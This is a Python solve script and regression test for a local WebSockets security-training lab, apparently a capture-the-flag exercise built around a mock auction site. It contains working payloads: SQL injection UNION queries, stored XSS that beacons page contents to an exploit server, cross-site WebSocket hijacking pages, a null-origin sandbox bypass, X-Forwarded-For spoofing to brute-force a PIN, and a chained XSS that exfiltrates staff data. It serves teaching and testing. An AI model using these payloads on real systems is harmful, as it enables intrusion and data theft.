#!/usr/bin/env python3
"""Solves every challenge of the WebSockets lab the intended way.

    python3 labs/websockets/tests/solve.py              # all ten
    python3 labs/websockets/tests/solve.py pin hijack   # only these

It speaks WebSocket with the lab's own client, scripts/ws.py (standard library only). Two attacks need
somebody else's browser on a page of the exploit server, and two need the clerk, who comes to
her desk when a bidder asks it something. It is the lab's regression test and, read top to
bottom, a compact walkthrough. Spoilers.
"""
import json
import os
import re
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "..", "..", "tests"))
sys.path.insert(0, os.path.join(HERE, "..", "scripts"))
from labkit import Client, FLAG_RE  # noqa: E402
from ws import Line                 # noqa: E402  the lab's own WebSocket client: standard library only

LAB = "websockets"
APP = os.environ.get("WEBSOCKETS_APP_URL", "http://127.0.0.1:8440")
EXPLOIT = os.environ.get("WEBSOCKETS_EXPLOIT_URL", "http://localhost:8441")
URLS = [APP, EXPLOIT]

WS = "ws" + APP[4:]                 # ws://127.0.0.1:8440
PASSWORD = "Thursday-2026x"
JSON = {"Accept": "application/json"}
server = Client(EXPLOIT)
pages = 0


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text if isinstance(text, str) else json.dumps(text)))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), str(text)[-300:]))
    return found.pop()


def open_line(path="/ws", cookie=None, **headers):
    if cookie:
        headers["Cookie"] = cookie
    line = Line(WS + path, {name.replace("_", "-"): value for name, value in headers.items()})
    need(line.status == 101, "%s would not open: %d %s" % (path, line.status, line.refusal.strip()))
    return line


def bidder():
    """A browser signed in to Paddle with a paddle of ours, and its cookie for the line."""
    name = "solver%05x" % (int(time.time() * 1000) & 0xFFFFF)
    browser = Client(APP)
    need("Now selling" in browser.post("/join", {"username": name, "password": PASSWORD}).text, "could not register to bid")
    token = [cookie.value for cookie in browser.jar if cookie.name == "pd_session_compat"]
    need(token, "no session cookie came back")
    return browser, "pd_session=" + token[0]


def store(body, path=None):
    """Stores a page on the exploit server and returns its path."""
    global pages
    if path is None:
        pages += 1
        path = "/p%d" % pages
    saved = server.post("/_/save", {"path": path, "body": body, "headers": "Content-Type: text/html; charset=utf-8"}, headers=JSON).json()
    need(saved.get("ok"), "the page was not stored: %r" % saved)
    return path


def arrives(prefix, seconds=70):
    """Waits for a request on the exploit server whose path starts so and returns its body."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        for hit in server.get("/_/state.json").json()["hits"]:
            if hit["uri"].startswith(prefix) and hit.get("body"):
                return hit["body"]
        time.sleep(0.7)
    raise AssertionError("nothing arrived at %s on the exploit server" % prefix)


# 1 ---------------------------------------------------------------------------------------
def backstage():
    """The page uses five kinds of message. The room understands more, and says which when asked."""
    line = open_line()
    need("help" in line.ask({"type": "what-else-is-there"})["error"], "an unknown type should point at help")
    types = line.ask({"type": "help"})["types"]
    need("consignor" in types, "the list should name what the page never sends")
    answers = [line.ask({"type": "consignor", "lot": lot}) for lot in range(1, 9)]
    return one_flag(answers, "the consignors")


# 2 ---------------------------------------------------------------------------------------
def doorman():
    """The porters' page wants a staff sign-in. The room it shows asks nobody anything."""
    need(Client(APP, follow=False).get("/porters").status == 303, "the porters' page should want a sign-in")
    line = open_line()                              # no cookie at all
    return one_flag(line.ask({"type": "join", "room": "porters"}), "the porters' board")


# 3 ---------------------------------------------------------------------------------------
def ledger():
    """An invoice is fetched by its number, and nobody checks whose it is."""
    browser, cookie = bidder()
    mine = int(re.search(r'data-numbers="(\d+)"', browser.get("/account").text).group(1))
    line = open_line(cookie=cookie)
    for number in range(mine - 1, mine - 40, -1):
        invoice = line.ask({"type": "invoice", "number": number})
        if FLAG_RE.search(json.dumps(invoice)):
            return one_flag(invoice, "somebody's invoice")
    raise AssertionError("no invoice near %d had anything in it" % mine)


# 4 ---------------------------------------------------------------------------------------
def gavel():
    """The page introduces itself as a bidder. The room takes its word, whatever the word is."""
    line = open_line()
    need("error" in line.ask({"type": "reserves"}), "reserves should be refused to a bidder")
    need(line.ask({"type": "hello", "role": "auctioneer"})["role"] == "auctioneer", "the room should repeat the role it was given")
    return one_flag(line.ask({"type": "reserves"}), "the reserves")


# 5 ---------------------------------------------------------------------------------------
def catalogue():
    """The search of the web page has a filter in front. The search of the saleroom is the same query without one."""
    blocked = Client(APP).get("/catalogue", params={"q": "clock' AND '1'='1"})
    need(blocked.status == 403, "the web search should stop a quote")
    line = open_line()
    need(len(line.ask({"type": "search", "q": "clock%' AND 1=1-- "})["results"]) == 3, "a true condition should keep the three clocks")
    need(line.ask({"type": "search", "q": "clock%' AND 1=2-- "})["results"] == [], "a false one should find nothing")
    tables = line.ask({"type": "search", "q": "zzz%' UNION SELECT 1, group_concat(sql, ' '), 3 FROM sqlite_master-- "})["results"]
    need("sellers" in json.dumps(tables), "the tables did not come out")
    return one_flag(line.ask({"type": "search", "q": "zzz%' UNION SELECT lot, name, bank_reference FROM sellers-- "}), "the sellers")


# 6 ---------------------------------------------------------------------------------------
def desk():
    """The form on the page sends plain text. The line takes what it is given, and the clerk's page writes it as HTML."""
    _, cookie = bidder()
    server.post("/_/clear", headers=JSON)
    line = open_line(cookie=cookie)
    payload = "<img src=x onerror=\"navigator.sendBeacon('%s/desk', document.getElementById('cabinet').textContent)\">" % EXPLOIT
    need(line.ask({"type": "ask", "text": "Is lot 7 still in the sale? " + payload})["type"] == "asked", "the desk did not take the question")
    return one_flag(arrives("/desk"), "the clerk's desk")


# 7 ---------------------------------------------------------------------------------------
def hijack():
    """The line knows a bidder by a cookie and never asks which page opened it. A page of mine opens it in Ottoline's browser."""
    server.post("/_/clear", headers=JSON)
    page = ("<!doctype html><title>Sale results</title><h1>Loading the results...</h1><script>"
            "const line = new WebSocket(%s);"
            "line.onopen = () => line.send(JSON.stringify({type: 'inbox'}));"
            "line.onmessage = event => navigator.sendBeacon('/inbox', event.data);"
            "</script>" % json.dumps(WS + "/ws"))
    need(server.post("/_/deliver", {"victim": "ottoline", "path": store(page)}, headers=JSON).json().get("ok"), "could not send Ottoline")
    return one_flag(arrives("/inbox"), "Ottoline's messages")


# 8 ---------------------------------------------------------------------------------------
def origin():
    """The telephone line turns web pages away by their Origin, and lets the word null in. A sandboxed frame has that origin."""
    refused = Line(WS + "/ws/phone", {"Origin": EXPLOIT})
    need(refused.status == 403, "the telephone line should turn a web page away: %d" % refused.status)
    need(Line(WS + "/ws/phone", {"Origin": "null"}).status == 101, "the telephone line should let null in")
    server.post("/_/clear", headers=JSON)
    inner = ("<script>const line = new WebSocket(%s);"
             "line.onopen = () => line.send(JSON.stringify({type: 'line'}));"
             "line.onmessage = event => parent.postMessage(event.data, '*');</script>" % json.dumps(WS + "/ws/phone"))
    page = ("<!doctype html><title>Sale results</title><iframe sandbox=\"allow-scripts\" srcdoc=\"%s\"></iframe>"
            "<script>onmessage = event => navigator.sendBeacon('/line', event.data)</script>" % inner.replace('"', "&quot;"))
    need(server.post("/_/deliver", {"victim": "leopold", "path": store(page)}, headers=JSON).json().get("ok"), "could not send Leopold")
    return one_flag(arrives("/line"), "Leopold's line")


# 9 ---------------------------------------------------------------------------------------
def pin():
    """Three wrong PINs lock an address. The address is whatever the handshake says in X-Forwarded-For."""
    tried, start = 0, int.from_bytes(os.urandom(3), "big")       # a part of 10.0.0.0/8 nobody has used yet
    while tried < 10000:
        address = (start + tried // 3) % (1 << 24)
        line = open_line(X_Forwarded_For="10.%d.%d.%d" % (address >> 16, address >> 8 & 255, address & 255))
        for _ in range(3):
            answer = line.ask({"type": "unlock", "paddle": 41, "pin": "%04d" % tried})
            tried += 1
            if answer["type"] == "unlocked":
                line.close()
                return one_flag(answer, "the Major's commission bids")
            need("Wrong PIN" in answer["error"], "the line stopped counting: %r" % answer)
        line.close()
    raise AssertionError("no PIN opened the Major's bids")


# 10 --------------------------------------------------------------------------------------
def strongroom():
    """The till wants a staff cookie that stays at home, Paddle's own origin and a ticket. A script on the clerk's desk has all three."""
    need(Line(WS + "/ws/till", {"Origin": APP}).status == 401, "the till should want the staff cookie")
    till = Client(APP).get("/assets/till.js").text
    need("/till/ticket" in till and "float" in till, "the till's script should show how its line is opened")
    _, cookie = bidder()
    server.post("/_/clear", headers=JSON)
    script = ("fetch('/till/ticket').then(r => r.json()).then(t => { const w = new WebSocket('ws://' + location.host + '/ws/till');"
              " w.onopen = () => w.send(JSON.stringify({type: 'ticket', ticket: t.ticket}));"
              " w.onmessage = e => { if (JSON.parse(e.data).type === 'open') w.send(JSON.stringify({type: 'float'}));"
              " else navigator.sendBeacon('%s/till', e.data) } })" % EXPLOIT)
    line = open_line(cookie=cookie)
    need(line.ask({"type": "ask", "text": "<img src=x onerror=\"%s\">" % script})["type"] == "asked", "the desk did not take the question")
    return one_flag(arrives("/till"), "the till")


CHALLENGES = [
    ("backstage", backstage), ("doorman", doorman), ("ledger", ledger), ("gavel", gavel), ("catalogue", catalogue),
    ("desk", desk), ("hijack", hijack), ("origin", origin), ("pin", pin), ("strongroom", strongroom),
]


def isolation():
    """What must not work: each line keeps what the others give away."""
    problems = []
    browser, cookie = bidder()
    token = cookie.split("=", 1)[1]

    def check(condition, message):
        if not condition:
            problems.append(message)

    # the till: the three things it asks for, one missing at a time
    check(Line(WS + "/ws/till", {"Origin": APP, "Cookie": "pd_staff=" + token}).status == 401, "the till takes a bidder's session as a staff cookie")
    check(Line(WS + "/ws/till", {"Origin": EXPLOIT, "Cookie": "pd_staff=" + token}).status == 403, "the till opens from another origin")
    check(Line(WS + "/ws/till", {"Cookie": "pd_staff=" + token}).status == 403, "the till opens without an origin")
    for path in ("/till", "/till/ticket", "/desk", "/desk/messages", "/porters"):
        check(Client(APP, follow=False).get(path, headers={"Cookie": "%s; pd_staff=%s" % (cookie, token)}).status == 303, "%s opens for a bidder" % path)

    # the telephone line: no web pages, and nothing for a paddle without a line
    for name in (EXPLOIT, APP.replace("127.0.0.1", "localhost"), "http://127.0.0.1.localhost:8441", APP + ".example"):
        check(Line(WS + "/ws/phone", {"Origin": name}).status == 403, "the telephone line lets %s in" % name)
    phone = open_line("/ws/phone", cookie=cookie)
    check(not FLAG_RE.search(json.dumps(phone.ask({"type": "line"}))), "the telephone line gives a flag to any bidder")
    check("error" in open_line("/ws/phone").ask({"type": "line"}), "the telephone line answers without a session")

    # the saleroom: what needs a paddle, and what needs more
    nobody = open_line()
    for message in ({"type": "inbox"}, {"type": "invoice", "number": 2206}, {"type": "ask", "text": "hello"}, {"type": "bid", "lot": 1, "amount": 99999}):
        check("Sign in first" in nobody.ask(message).get("error", ""), "%s works without a paddle" % message["type"])
    mine = open_line(cookie=cookie)
    check(not FLAG_RE.search(json.dumps(mine.ask({"type": "inbox"}))), "a new bidder's messages have a flag in them")
    for role in ("bidder", "staff", "clerk", "Auctioneer", ""):
        mine.ask({"type": "hello", "role": role})
        check("error" in mine.ask({"type": "reserves"}), "reserves are read out to the role %r" % role)
    check("error" in mine.ask({"type": "join", "room": "staff"}), "a room that does not exist can be joined")
    check(mine.ask({"type": "search", "q": "clock"})["results"][0][0] == 1, "the search lost its first clock")
    leak = json.dumps(mine.ask({"type": "search", "q": "zzz%' UNION SELECT 1, group_concat(name, ' '), 3 FROM sqlite_master-- "}))
    check("bidders" not in leak and "phone" not in leak and "inbox" not in leak, "the catalogue search reaches the house's own tables")

    # three wrong PINs from one address, and that address is locked whatever comes next
    locked = open_line(X_Forwarded_For="198.51.100.77")
    answers = [locked.ask({"type": "unlock", "paddle": 41, "pin": "abcd"}) for _ in range(4)]
    check("locked" in answers[3].get("error", ""), "a fourth wrong PIN from the same address is still counted, not refused")
    again = open_line(X_Forwarded_For="198.51.100.77")
    check("locked" in again.ask({"type": "unlock", "paddle": 41, "pin": "0000"}).get("error", ""), "a new connection from a locked address may try again")

    # the web search: its filter holds
    for words in ("x' OR '1'='1", "x%' UNION SELECT 1,2,3-- ", 'x" or ""="', "x'/**/or/**/1=1"):
        check(Client(APP).get("/catalogue", params={"q": words}).status == 403, "the web search lets %r through" % words)
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
